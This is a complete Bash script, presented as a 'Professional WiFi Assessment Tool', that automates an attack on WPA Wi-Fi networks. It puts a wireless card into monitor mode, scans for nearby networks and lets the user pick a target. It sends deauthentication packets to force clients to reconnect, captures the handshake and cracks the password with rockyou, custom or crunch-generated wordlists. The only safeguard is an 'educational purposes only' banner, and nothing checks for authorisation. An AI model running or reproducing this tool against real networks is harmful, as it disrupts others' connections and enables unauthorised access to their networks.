#!/bin/bash

# ============================================
# Enhanced Wi-Fi Penetration Testing Script
# Author: Krish Ghosh
# Organization: hackers-eye.in
# Version: 2.0
# ============================================

# Color codes for better output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color
BOLD='\033[1m'
UNDERLINE='\033[4m'

# Logging function
log_message() {
    echo -e "${GREEN}[$(date '+%Y-%m-%d %H:%M:%S')]${NC} $1"
}

log_error() {
    echo -e "${RED}[ERROR]${NC} $1" >&2
}

log_warning() {
    echo -e "${YELLOW}[WARNING]${NC} $1"
}

log_info() {
    echo -e "${CYAN}[INFO]${NC} $1"
}

# Function to check if running as root
check_root() {
    if [[ $EUID -ne 0 ]]; then
        log_error "This script must be run as root!"
        exit 1
    fi
}

# Function to check required tools
check_dependencies() {
    local dependencies=("aircrack-ng" "iwconfig" "ifconfig" "killall")
    local missing=()
    
    for cmd in "${dependencies[@]}"; do
        if ! command -v $cmd &> /dev/null; then
            missing+=("$cmd")
        fi
    done
    
    if [[ ${#missing[@]} -gt 0 ]]; then
        log_error "Missing dependencies: ${missing[*]}"
        log_info "Install with: apt-get install aircrack-ng wireless-tools net-tools psmisc"
        exit 1
    fi
}

# Function to display banner
show_banner() {
    clear
    echo -e "${PURPLE}"
    echo "
 █████╗ ███████╗██████╗  ██████╗  ██████╗██████╗  █████╗  ██████╗██╗  ██╗
██╔══██╗██╔════╝██╔══██╗██╔═══██╗██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝
███████║█████╗  ██████╔╝██║   ██║██║     ██████╔╝███████║██║     █████╔╝ 
██╔══██║██╔══╝  ██╔══██╗██║   ██║██║     ██╔══██╗██╔══██║██║     ██╔═██╗ 
██║  ██║███████╗██║  ██║╚██████╔╝╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗
╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝
                                                                         

                 Professional WiFi Assessment Tool
    "
    echo -e "${CYAN}            Enhanced Wi-Fi Penetration Testing Tool${NC}"
    echo -e "${YELLOW}            Author: Krish Ghosh | hackerseye.in${NC}"
    echo -e "${BLUE}            Version: 2.0 | Use Responsibly${NC}"
    echo -e "${RED}            WARNING: For educational purposes only!${NC}"
    echo ""
}

# Function to cleanup on exit
cleanup() {
    log_message "Cleaning up..."
    
    # Kill background processes
    killall airodump-ng aireplay-ng 2>/dev/null
    
    # Stop monitor mode
    if [[ -n $interface_mon ]] && [[ -d "/sys/class/net/${interface_mon}" ]]; then
        airmon-ng stop $interface_mon &>/dev/null
        log_info "Stopped monitor mode on $interface_mon"
    fi
    
    # Restart network services if needed
    if [[ "$restart_network" == "true" ]]; then
        service NetworkManager restart &>/dev/null
        service wpa_supplicant restart &>/dev/null
    fi
    
    log_message "Cleanup completed."
}

# Function to list interfaces
list_interfaces() {
    echo -e "\n${CYAN}Available wireless interfaces:${NC}"
    echo "====================================="
    
    # Use iwconfig to find wireless interfaces
    local interfaces=($(iwconfig 2>/dev/null | grep -E "^[a-zA-Z0-9]" | awk '{print $1}'))
    
    if [[ ${#interfaces[@]} -eq 0 ]]; then
        log_error "No wireless interfaces found!"
        log_info "Make sure your wireless card is connected and drivers are installed."
        exit 1
    fi
    
    for i in "${!interfaces[@]}"; do
        local status=$(iwconfig ${interfaces[$i]} 2>/dev/null | grep -o "Mode:[A-Za-z]*" | cut -d: -f2)
        local mac=$(ip link show ${interfaces[$i]} 2>/dev/null | grep -o "link/ether [0-9a-f:]*" | cut -d' ' -f2)
        echo -e "${GREEN}$((i+1)).${NC} ${interfaces[$i]} - MAC: ${mac:-Unknown} - Mode: ${status:-Unknown}"
    done
    
    echo ""
}

# Function to put interface in monitor mode
enable_monitor_mode() {
    local interface=$1
    
    log_message "Putting $interface into monitor mode..."
    
    # Check if already in monitor mode
    if iwconfig $interface 2>/dev/null | grep -q "Mode:Monitor"; then
        log_info "$interface is already in monitor mode"
        echo "${interface}"
        return
    fi
    
    # Kill interfering processes
    airmon-ng check kill &>/dev/null
    
    # Start monitor mode
    local output=$(airmon-ng start $interface 2>/dev/null)
    local monitor_iface=$(echo "$output" | grep -o "monitor mode enabled on \([a-zA-Z0-9]*\)" | awk '{print $5}')
    
    if [[ -z $monitor_iface ]]; then
        monitor_iface="${interface}mon"
    fi
    
    if [[ -d "/sys/class/net/$monitor_iface" ]]; then
        log_info "Monitor mode enabled on $monitor_iface"
        echo "$monitor_iface"
    else
        log_error "Failed to enable monitor mode on $interface"
        exit 1
    fi
}

# Function to scan networks
scan_networks() {
    local monitor_iface=$1
    
    echo -e "\n${CYAN}Scanning for Wi-Fi networks...${NC}"
    echo -e "${YELLOW}Press Ctrl+C to stop scanning when you find your target${NC}"
    echo ""
    
    # Run airodump-ng in background and capture PID
    timeout 60 airodump-ng $monitor_iface --output-format csv -w scan_output 2>/dev/null &
    local scan_pid=$!
    
    # Show progress
    for i in {1..60}; do
        if ! ps -p $scan_pid > /dev/null; then
            break
        fi
        echo -ne "Scanning... $i/60 seconds\r"
        sleep 1
    done
    
    kill $scan_pid 2>/dev/null
    wait $scan_pid 2>/dev/null
    
    # Parse and display results
    if [[ -f "scan_output-01.csv" ]]; then
        echo -e "\n\n${GREEN}Detected Networks:${NC}"
        echo "=================================================================================="
        printf "${BOLD}%-4s %-18s %-8s %-4s %-12s %-10s %s${NC}\n" "#" "BSSID" "CH" "PWR" "ENC" "CIPHER" "ESSID"
        echo "=================================================================================="
        
        local count=0
        while IFS=, read -r bssid first last channel speed privacy cipher auth power beacons iv lan_ip id_length essid key; do
            if [[ $bssid =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]] && [[ $count -lt 20 ]]; then
                count=$((count + 1))
                essid_clean=$(echo "$essid" | sed 's/"//g' | cut -c1-20)
                printf "${CYAN}%-4s${NC} %-18s %-8s %-4s %-12s %-10s %s\n" \
                    "$count" "$bssid" "$channel" "$power" "$privacy" "$cipher" "$essid_clean"
            fi
        done < <(tail -n +2 scan_output-01.csv | head -20)
        
        echo "=================================================================================="
    else
        log_error "No networks found or scan failed"
        exit 1
    fi
}

# Function to capture handshake
capture_handshake() {
    local bssid=$1
    local channel=$2
    local monitor_iface=$3
    
    local capture_file="handshake_$(date +%Y%m%d_%H%M%S)"
    
    log_message "Starting handshake capture on channel $channel..."
    log_info "Capture file: ${capture_file}-01.cap"
    
    # Start airodump-ng for the specific target
    xterm -e "airodump-ng --bssid $bssid --channel $channel --write $capture_file $monitor_iface" &
    local airodump_pid=$!
    
    sleep 5
    
    # Send deauth packets
    log_message "Sending deauthentication packets..."
    aireplay-ng --deauth 15 -a $bssid $monitor_iface &>/dev/null
    
    sleep 10
    
    # Check for handshake
    local handshake_captured=false
    if [[ -f "${capture_file}-01.cap" ]]; then
        if aircrack-ng ${capture_file}-01.cap 2>/dev/null | grep -q "1 handshake"; then
            handshake_captured=true
            log_info "Handshake captured successfully!"
        fi
    fi
    
    kill $airodump_pid 2>/dev/null
    
    if [[ "$handshake_captured" == "true" ]]; then
        echo "${capture_file}"
    else
        log_warning "No handshake captured yet"
        echo ""
    fi
}

# Function to crack handshake
crack_handshake() {
    local capture_file=$1
    local bssid=$2
    
    echo -e "\n${CYAN}Select wordlist:${NC}"
    echo "1. Use built-in rockyou.txt (requires download)"
    echo "2. Use custom wordlist"
    echo "3. Use crunch to generate wordlist"
    echo -n "Enter choice [1-3]: "
    read wordlist_choice
    
    local wordlist_path=""
    
    case $wordlist_choice in
        1)
            # Check for rockyou.txt
            if [[ -f "/usr/share/wordlists/rockyou.txt.gz" ]] && [[ ! -f "/usr/share/wordlists/rockyou.txt" ]]; then
                log_message "Extracting rockyou.txt..."
                gunzip /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
            fi
            
            if [[ -f "/usr/share/wordlists/rockyou.txt" ]]; then
                wordlist_path="/usr/share/wordlists/rockyou.txt"
            else
                log_warning "rockyou.txt not found. Using default wordlist."
                wordlist_path="wordlist.txt"
                echo "password\n12345678\nadmin123\n" > $wordlist_path
            fi
            ;;
        2)
            echo -n "Enter path to wordlist: "
            read custom_wordlist
            if [[ -f "$custom_wordlist" ]]; then
                wordlist_path="$custom_wordlist"
            else
                log_error "Wordlist not found!"
                return 1
            fi
            ;;
        3)
            echo -n "Enter pattern for crunch (e.g., 8 8 0123456789): "
            read crunch_pattern
            echo -n "Enter output file name: "
            read crunch_output
            log_message "Generating wordlist with crunch..."
            crunch $crunch_pattern -o $crunch_output 2>/dev/null
            wordlist_path="$crunch_output"
            ;;
        *)
            log_error "Invalid choice!"
            return 1
            ;;
    esac
    
    if [[ -z "$wordlist_path" ]] || [[ ! -f "$wordlist_path" ]]; then
        log_error "Wordlist not available!"
        return 1
    fi
    
    log_message "Starting brute-force attack..."
    log_info "Wordlist: $wordlist_path"
    log_info "This may take a while..."
    
    aircrack-ng -w "$wordlist_path" -b "$bssid" "${capture_file}-01.cap"
    
    echo ""
    read -p "Press Enter to continue..."
}

# Main execution
main() {
    # Set trap for cleanup
    trap cleanup EXIT INT TERM
    
    # Initial checks
    check_root
    check_dependencies
    
    # Show banner
    show_banner
    
    # List interfaces
    list_interfaces
    
    # Select interface
    echo -n "Select interface number or enter interface name: "
    read interface_choice
    
    if [[ $interface_choice =~ ^[0-9]+$ ]]; then
        interfaces=($(iwconfig 2>/dev/null | grep -E "^[a-zA-Z0-9]" | awk '{print $1}'))
        if [[ $interface_choice -le ${#interfaces[@]} ]]; then
            interface=${interfaces[$((interface_choice-1))]}
        else
            log_error "Invalid selection!"
            exit 1
        fi
    else
        interface=$interface_choice
    fi
    
    log_info "Selected interface: $interface"
    
    # Enable monitor mode
    interface_mon=$(enable_monitor_mode $interface)
    restart_network="true"
    
    # Scan networks
    scan_networks $interface_mon
    
    # Select target
    echo -ne "\n${CYAN}Enter target BSSID: ${NC}"
    read target_bssid
    
    echo -n "Enter target channel: "
    read target_channel
    
    # Capture handshake
    capture_file=$(capture_handshake $target_bssid $target_channel $interface_mon)
    
    if [[ -z "$capture_file" ]]; then
        log_warning "No handshake captured. Try again with more deauth packets? (y/n)"
        read retry
        if [[ "$retry" == "y" || "$retry" == "Y" ]]; then
            capture_file=$(capture_handshake $target_bssid $target_channel $interface_mon)
        fi
    fi
    
    if [[ -n "$capture_file" ]]; then
        # Crack handshake
        crack_handshake $capture_file $target_bssid
    else
        log_error "Failed to capture handshake. Exiting."
    fi
}

# Start the script
main
